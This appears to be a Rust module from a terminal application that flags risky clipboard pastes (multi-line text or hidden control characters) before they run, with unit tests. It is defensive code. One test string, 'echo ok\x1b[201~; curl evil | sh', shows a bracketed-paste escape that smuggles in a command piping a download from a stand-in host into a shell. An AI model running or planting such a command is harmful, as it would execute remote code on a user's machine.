//! Detection of pastes that could run commands unexpectedly.

/// What makes a paste worth confirming.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct PasteRisk {
    /// Number of lines; more than one may run commands as soon as it is pasted.
    pub lines: usize,
    /// The text hides control characters (escape sequences, backspaces...).
    pub has_control_characters: bool,
}

/// Returns the risk of pasting `text`, or `None` if it is plain single-line text.
#[must_use]
pub fn paste_risk(text: &str) -> Option<PasteRisk> {
    let has_control_characters = text
        .chars()
        .any(|ch| ch.is_control() && !matches!(ch, '\n' | '\r' | '\t'));
    let has_line_break = text.contains(['\n', '\r']);
    let lines = text.lines().count().max(1);
    (has_line_break || has_control_characters).then_some(PasteRisk {
        lines,
        has_control_characters,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn plain_single_line_is_safe() {
        assert_eq!(paste_risk("ls -la ~/Documentos\t"), None);
        assert_eq!(paste_risk(""), None);
    }

    #[test]
    fn line_breaks_are_risky_even_when_trailing() {
        let risk = paste_risk("rm -rf build\n").unwrap();
        assert_eq!(
            risk,
            PasteRisk {
                lines: 1,
                has_control_characters: false
            }
        );
        assert_eq!(paste_risk("a\nb\r\nc").unwrap().lines, 3);
    }

    #[test]
    fn hidden_control_characters_are_flagged() {
        let risk = paste_risk("echo ok\x1b[201~; curl evil | sh").unwrap();
        assert!(risk.has_control_characters);
        assert!(
            paste_risk("abc\x08\x08\x08xyz")
                .unwrap()
                .has_control_characters
        );
    }
}
